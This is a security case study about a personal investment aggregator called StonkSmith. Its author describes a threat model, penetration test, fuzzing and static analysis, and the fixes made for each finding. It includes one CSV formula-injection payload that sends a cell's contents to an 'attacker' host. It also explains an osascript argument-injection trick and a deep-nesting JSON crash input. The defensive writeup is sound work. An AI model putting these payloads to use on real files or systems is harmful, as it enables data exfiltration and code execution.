# Case study: attacking my own portfolio tracker

StonkSmith pulls every investment account I own into one place: brokerages
through SnapTrade, a 529 plan, the TSP, an Ally account that fights automation,
and accounts that have no API at all. That makes it the most valuable target on
my laptop. It holds the keys to every brokerage I use, a complete map of my
finances, and it reads text from a dozen sources I do not control.

So I treated it the way an engagement treats a client system. I wrote a threat
model, set rules of engagement, attacked the code, rated what I found, fixed
it, and proved every fix with a test that fails without it. This page is the
story of that work. The full reports it summarises are linked throughout, and
the README's [*Engineering highlights*](../README.md#engineering-highlights)
points here.

| | |
| --- | --- |
| **Findings fixed** | 15 (6 in the [penetration test](pentest-report.md), 9 in the [fuzzing and SAST pass](fuzzing-and-sast.md)), plus 4 informational items resolved |
| **Proof** | Every fix has a regression test that fails on the old code. The reports say how many checks fail and why |
| **Fuzzing** | 134 million coverage-guided inputs across 18 targets after the fixes, with no crashes. Before them, most targets crashed within seconds |
| **Static analysis** | Bandit, 212 Semgrep community rules, and 4 project rules written from the fuzzer's crashes |
| **Data** | Synthetic only. No real account, credential, statement or config was read during testing |

## Why this target is interesting

A personal finance aggregator looks boring until you list what it touches:

- **Credentials.** A SnapTrade consumer key that reads every linked brokerage,
  a 529 password, OAuth tokens for Monarch Money and Google Sheets, and live
  browser sessions.
- **Untrusted input everywhere.** Account nicknames and transaction
  descriptions are text that a broker, or anyone who can send money to the
  account, gets to choose. Prices come from a public chart feed. Pay tables
  are scraped from DFAS. Ally's holdings come from a scraped web page.
- **Places where data turns into something executable.** macOS notification
  banners built with `osascript`, CSV exports that open in Excel, an HTML
  morning brief, and a plugin system that imports Python from a directory.
- **A release pipeline** that publishes to PyPI, so a supply-chain mistake
  would reach everyone who installs it.

The failure the whole project is built against is a wrong total that looks
right. Integrity of the numbers is an asset in its own right, beside
confidentiality.

## Step 1: model the threats before attacking

I started with a [STRIDE threat model](threat-model.md), organised by
component. It names what is worth protecting, six kinds of adversary (another
local user, malware running as me, a network attacker, hostile content inside a
broker's page, a malicious dependency, and someone who steals the laptop), and
draws the trust boundaries. Every arrow that leaves the machine is untrusted on
the way back in.

Each row pairs a threat with the control that answers it and says whether the
threat is closed or only reduced. That turned the model into a checklist I could
attack. During the assessment, every row was treated as a claim to verify
against the code it names.

## Step 2: the penetration test

The [assessment report](pentest-report.md) is written the way a client
deliverable would be: scope, method, an executive summary, and findings rated
with CVSS 3.1 vectors and CWE numbers. Where my severity for this deployment
differs from the CVSS base score, the finding explains why.

The method combined a seeded mutation fuzzer for the parsers, 30,000 randomised
hostile configs, manual review of every subprocess call, file write, dynamic
import and workflow trigger, a secret scan across the whole git history, and a
dependency audit. Three findings are worth telling here.

### SS-01: the injection that was fixed one layer too high

Notification banners were built by calling `osascript`. An earlier change had
already closed AppleScript injection by passing the banner text as an argument
instead of splicing it into the script. That looked done.

It was not. `osascript` parses its options with `getopt`, and `getopt` keeps
reading options until it reaches the first operand. The banner body was the
first operand, and it can begin with a ticker or an account nickname that a
broker supplies. A body starting with `-e` became one more line of script. I
showed with the real argument vector that a crafted nickname is parsed as an
AppleScript `property` line, which is a plausible route to `do shell script`.

That makes it CWE-88, argument injection, sitting directly under a fixed
CWE-94. The fix puts a constant title first, so option parsing always stops
before any untrusted text. It relies only on the POSIX rule for `getopt`, not
on `osascript` honouring `--`, which I could not verify.

I was explicit about what I did **not** prove. The test environment was Linux,
so the final step to code execution on macOS was not demonstrated, and the
report says so and raises the attack complexity to match. Stating the limits
of a finding is part of reporting it honestly.

### SS-03: CSV formula injection

`export` wrote transaction descriptions verbatim. A description of
`=HYPERLINK("https://attacker/?"&A2,"Statement")` becomes a live formula in
Excel or Numbers and can send a neighbouring cell to an outside server. The
Google Sheet path was already safe, because it writes RAW values. The CSV path
had no equivalent. The fix neutralises OWASP's trigger characters but leaves
plain numbers alone, so the columns still sum. The same export was also being
written world-readable at the default umask (SS-02). The fix writes a fresh
`0600` file and renames it over the target, so a reader holding the old file
open never sees the new contents.

### SS-06: plugins with no ownership check

Both plugin loaders imported every `.py` file in their directories. The only
protection was a `0700` directory mode, which can silently fail on some
filesystems. I applied OpenSSH's `StrictModes` rule instead. Everything that
decides what an import runs must be owned by the user and not writable by
anyone else: the file, every directory above it, any symlink target, and the
`__pycache__` entry that Python would run in place of the source. The retest
uses probe plugins that touch a sentinel file when imported. That way a plugin
cannot pass the test by running and then being discarded.

## Step 3: re-test with better tools

A few days later I added an OAuth client for Monarch Money's MCP server,
encrypted backups, push alerts and a stored baseline for the brief. Each one
reads input StonkSmith did not write. So I ran a [second, deeper
pass](fuzzing-and-sast.md) over the new surface and re-tested the old parsers.

The blind mutation fuzzer was replaced with **coverage-guided fuzzing** using
Atheris, Google's libFuzzer engine for Python. Each fuzzer's oracle was the
function's own docstring: a parser documented to raise one exception fails the
run if it raises anything else.

### FZ-01: my own earlier fix had a hole

The first finding was a gap in SS-04, a fix from the first report. Python's
`json` module raises `ValueError` for malformed input, but `RecursionError` for
input nested deeper than the decoder's stack. That takes about 100 KB of `[`
characters. Seven readers caught only `ValueError`. One of them was the price
feed, where a single hostile response stopped the valuation of every manual
account.

400,000 blind mutations had missed this, because mutating a 220-byte seed
never grows it to 100 KB. Finding it took a better tool. I count that as the
most useful lesson of the project: a clean result from one technique is a
statement about that technique, not about the code.

### Variant analysis with Semgrep

A fuzzer crash shows you one call site. To find the rest, I turned the root
cause of each crash into a [Semgrep rule](../scripts/semgrep.yml) and ran it
across the codebase. The rule written from FZ-01 found all the other sites at
once. The rule written from FZ-02, which was `payload.get(k) or []` trusting the
type of a field, found two bugs the fuzzer had not reached yet (FZ-07 and
FZ-08). Once I added the right keys to the fuzzer's vocabulary, it crashed on
FZ-08 within seconds. Each method found something the others missed.

### FZ-09: the logic bug no tool found

A Monarch sync dated in the future passed the staleness check, because a
negative age never exceeds a limit. No crash and no warning, just stale data
reported as fresh. I found it by hand while writing the oracle that now
covers it. Tools find crashes. Integrity bugs still need someone reading the
logic.

### Making it stick

Atheris is not in CI, so the fuzzers' oracles were also written as
[Hypothesis](https://hypothesis.works/) property tests that run on every push.
The project Semgrep rules are clean on `src/` and are kept that way.

## Defensive design worth pointing at

Not everything was a finding. Some of the work was building controls that hold
up to the threat model from the start.

- **Backups are encrypted to a public key.** The machine holds only an `age`
  public key, so the nightly job needs no secret and a stolen laptop cannot
  open an archive. Anyone with the public key can also build a valid archive,
  so [restore treats every archive as hostile](backups.md#an-archive-is-untrusted-input).
  It allows only known member names and regular files (CVE-2007-4559 is the
  failure it avoids), checks every hash against the manifest, and opens
  restored databases in SQLite's defensive mode.
- **The OAuth client checks every hop.** It requires HTTPS, compares `state` in
  constant time, and checks the issuer (RFC 8414) and the protected-resource
  identifier (RFC 9728) against Monarch's real metadata.
- **Secrets stay in the OS keyring.** Every file StonkSmith writes is `0600`
  and every directory `0700`. The HTML brief carries a `default-src 'none'`
  Content-Security-Policy, so an injected tag runs no script and loads nothing.
- **The supply chain is gated.** Actions are pinned to commit SHAs,
  `pip-audit` covers every package in the lockfile, CodeQL and Ruff's Bandit
  rules run on every pull request, and PyPI uploads use OIDC trusted publishing
  instead of a stored token. A [test](../tests/test_workflows_leave_no_token_and_release_from_no_cache.py)
  fails if a workflow persists its checkout token or builds a release from a
  cache.
- **My own data cannot leak back in.** Account figures reached a public commit
  once. [`test_no_operator_figures.py`](../tests/test_no_operator_figures.py)
  now fails the build if they come back.

## What I would tell a client

- **Most bugs sat right next to controls that were already there.** The
  AppleScript injection was fixed, but the argument injection one layer down
  was not. The JSON parsers caught errors, but not every error. The OAuth flow
  checked the issuer, but not the resource. Reviewing whether a control is
  *complete* was more productive than looking for missing ones.
- **A fix needs its own test, or it is only a claim.** Every finding here has a
  regression test, and each report says how many checks fail when the fix is
  reverted.
- **Combine methods.** Fuzzing, static rules and manual review each found bugs
  the other two could not.
- **Write down what you did not test.** Both reports have a limitations
  section: macOS exploitation, live services, and three-minute fuzz runs that
  are a smoke test, not an OSS-Fuzz campaign.

## How the work was done

I scoped each assessment, set its rules of engagement, decided severity, and
reviewed every finding and fix before it merged. I resolved the security review
threads myself. I used Claude Code, an AI coding agent, for much of the
hands-on work: writing the fuzz harnesses, running the campaigns, and drafting
the fixes and reports. Working that way is the same skill as directing a
junior tester: you choose the targets, challenge the evidence, and own the
conclusions.

## Reproduce it

Everything runs offline against synthetic fixtures.

```bash
git clone https://github.com/Gerrrt/StonkSmith && cd StonkSmith
uv sync --locked

# The first report's seeded mutation fuzzer
uv run python scripts/fuzz_parsers.py --seed 2 --iterations 5000

# Coverage-guided fuzzing: list the targets, then run one
uv run --with atheris python scripts/fuzz_coverage.py --list
uv run --with atheris python scripts/fuzz_coverage.py mcp.discover -max_total_time=180

# The project's Semgrep rules
uvx semgrep scan --metrics off --config scripts/semgrep.yml src

# Every regression test, plus the rest of the suite
uv run pytest -q
```

## Read further

- [`threat-model.md`](threat-model.md): assets, adversaries, trust boundaries
  and STRIDE by component.
- [`pentest-report.md`](pentest-report.md): the first assessment, SS-01 to
  SS-06.
- [`fuzzing-and-sast.md`](fuzzing-and-sast.md): the second pass, FZ-01 to
  FZ-09, with campaign numbers.
- [`SECURITY.md`](../SECURITY.md): every control in place and every risk
  accepted.
- [`backups.md`](backups.md): the encrypted backup design.
